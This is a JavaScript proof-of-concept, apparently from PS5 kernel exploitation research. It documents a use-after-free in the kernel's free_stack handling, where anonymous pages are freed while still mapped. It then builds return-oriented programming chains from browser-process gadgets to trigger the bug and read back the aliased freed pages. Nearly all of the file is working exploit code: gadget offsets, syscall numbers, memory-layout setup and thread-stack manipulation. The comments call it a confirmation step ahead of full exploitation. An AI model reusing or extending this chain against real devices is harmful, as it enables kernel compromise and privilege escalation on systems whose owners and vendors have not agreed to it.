// probe132 — free_stack object-gate correction: anonymous pages, not vnode.
//
// The previous analysis (research/free_stack_analysis.md) read the gate at
// 0x8066c08c as "type <= OBJT_VNODE(1) && OBJ_MIGHTBEDIRTY", i.e. vnode-only.
// That is inverted.  The kernel's object-type enum is the FreeBSD one:
//
//   0 OBJT_DEFAULT   1 OBJT_SWAP   2 OBJT_VNODE   3 OBJT_DEVICE ...
//
// _vm_object_allocate (0x80669ff0) sets `flags = OBJ_ONEMAPPING (0x2000)` for
// types 0 and 1 and `flags = 0` for type 2.  The gate is:
//
//   0x8066c08c  cmp byte [obj+0x9d], 1        ; type <= OBJT_SWAP
//   0x8066c094  ja  skip
//   0x8066c09a  test byte [obj+0xa1], 0x20    ; OBJ_ONEMAPPING
//   0x8066c0a2  je  skip
//
// So free_stack frees *anonymous / swap* pages that are still mapped.  The
// vnode case (type 2) is skipped.  The helper only removes the page from the
// object; it does NOT call pmap_advise / pmap_remove_all (verified: no call to
// 0x80af7f70 in 0x80db4xxx..0x80db4fxx; "freeing mapped page" KASSERT absent
// from the image).  Result: a live, writable PTE to a page that was returned
// to the free list.
//
// PS5 14.00 also uses 16 KiB VM pages: mmap/mprotect/madvise/mincore all mask
// with 0x3fff and shift by 14.  free_stack's `npages = (A - start) >> 14` is
// therefore in 16 KiB units.
//
// This probe is read-only after the free.  It:
//   1. maps 4 x 16 KiB at BASE, thread stack = BASE..BASE+0xC000, chain in
//      page 3 (BASE+0xC000);
//   2. the thread writes patterns into pages 0 and 2 (faulting them in, and
//      warming the TLB for those VAs on the thread's CPU);
//   3. calls free_stack with rsp in page 3  ->  A = BASE+0xC000, npages = 3,
//      so object pages 0 and 2 are freed (page 1 was never faulted);
//   4. immediately faults a *pre-created* anon VMA at NEW (fresh 2 MiB range),
//      which allocates one data page and one PTE page, then writes a marker;
//   5. reads the stale BASE pages back.  One of them will be the marker
//      (data-page alias) and/or PTE entries (page-table alias).
//
// No write to a freed page is performed after free_stack; this is a
// confirmation probe, not yet the exploitation step.
function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const backing = native_context.stage.backing;
  const S = (rva) => b + rva;
  const MOV_EDI = native_context.module + 0x25b5a51;   // mov edi,[rdi]; ret
  const STORE_EDI = b + 0x2bc07;                        // mov [rsi],edi; ret
  const WRAP = t.syscall_wrapper;
  const THR = S(0x1d470);
  const THR_EXIT = S(0x1b6d0);

  const BASE = 0x4100000000;      // 2 MiB aligned, free in WebContent
  const NEW = 0x5000000000;       // 2 MiB aligned, fresh PDE
  const STACKSZ = 0xC000;         // 3 pages; chain lives in page 3
  const CHAIN = BASE + STACKSZ;
  const P0 = 0x1122334455667788n;
  const P2 = 0x99aabbccddeeff00n;
  const MARK = 0xdeadbeefcafef00dn;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const fsRet = m(8), out0 = m(8), out2 = m(8), outN = m(8);
  const sv = m(8);
  const tls = m(0x40), ct = m(8), pt = m(8);
  const chainArena = m(0x800);

  // ---------- thread chain (runs with rsp in BASE+0xC000..) ----------
  const w = [];
  let ci = 0;
  const e = (x) => { write64(chainArena + ci * 8, x); ci++; };
  const pr = (g, x) => { e(g); e(x); };

  // touch page 0 and page 2 (TLB warm + resident)
  pr(t.pop_rdi, BASE);          pr(t.pop_rax, P0); e(t.store_rax);
  pr(t.pop_rdi, BASE + 0x8000); pr(t.pop_rax, P2); e(t.store_rax);

  // free_stack(): rax = 0x26c, all args ignored
  pr(t.pop_rax, 0x26c);
  pr(t.pop_rdi, 0); pr(t.pop_rsi, 0); pr(t.pop_rdx, 0);
  pr(t.pop_rcx, 0); pr(t.pop_r8, 0);  pr(t.pop_r9, 0);
  e(WRAP);
  pr(t.pop_rdi, fsRet); e(t.store_rax);

  // fault the pre-created NEW VMA: data page + PTE page come from the
  // free list, i.e. very likely the two pages just freed.
  pr(t.pop_rdi, NEW); pr(t.pop_rax, MARK); e(t.store_rax);

  // read the stale aliases back (4 bytes each, low half of the slots)
  pr(t.pop_rdi, BASE);          e(MOV_EDI); pr(t.pop_rsi, out0); e(STORE_EDI);
  pr(t.pop_rdi, BASE + 0x8000); e(MOV_EDI); pr(t.pop_rsi, out2); e(STORE_EDI);
  pr(t.pop_rdi, NEW);           e(MOV_EDI); pr(t.pop_rsi, outN); e(STORE_EDI);

  e(THR_EXIT);
  const chainLen = ci * 8;

  // ---------- thread param ----------
  const p = m(0x68);
  write64(p + 0x00, t.pop_rax);     // start_func: eats the stack sentinel
  write64(p + 0x08, 0);
  write64(p + 0x10, BASE);          // stack_base
  write64(p + 0x18, STACKSZ);       // stack_size
  write64(p + 0x20, tls);
  write64(p + 0x28, 0);
  write64(p + 0x30, ct);
  write64(p + 0x38, pt);

  const ts = m(16);
  write64(ts, 0);
  write64(ts + 8, 50000000n);       // 50 ms

  // ---------- main chain ----------
  const calls = [];
  calls.push({ address: S(0x1d450), args: [BASE, 0x10000, 3, 0x1012, -1, 0], tag: 'mapbase' });
  calls.push({ address: S(0x1cb00), args: [1, 1, 0, sv], tag: 'sp' });
  calls.push({ address: S(0x1d450), args: [NEW, 0x4000, 3, 0x1012, -1, 0], tag: 'mapnew' });

  // write(chainArena) -> socketpair -> read into BASE+0xC000
  calls.push({ raw: [
    t.pop_rdi, sv, MOV_EDI,
    t.pop_rsi, chainArena,
    t.pop_rdx, chainLen,
    t.pop_rax, 4,
    t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag: 'wchain' });
  calls.push({ raw: [
    t.pop_rdi, sv + 4, MOV_EDI,
    t.pop_rsi, CHAIN,
    t.pop_rdx, chainLen,
    t.pop_rax, 3,
    t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag: 'rchain' });

  calls.push({ address: THR, args: [p, 0x68], tag: 'thr' });
  calls.push({ raw: [
    t.pop_rax, 240, t.pop_rdi, ts,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag: 'sleep' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'fsret', addr: fsRet, length: 8 },
    { tag: 'out0', addr: out0, length: 8 },
    { tag: 'out2', addr: out2, length: 8 },
    { tag: 'outn', addr: outN, length: 8 },
    { tag: 'base0', addr: BASE, length: 16 },
    { tag: 'base2', addr: BASE + 0x8000, length: 16 },
    { tag: 'new0', addr: NEW, length: 16 },
  ];
  return calls;
}
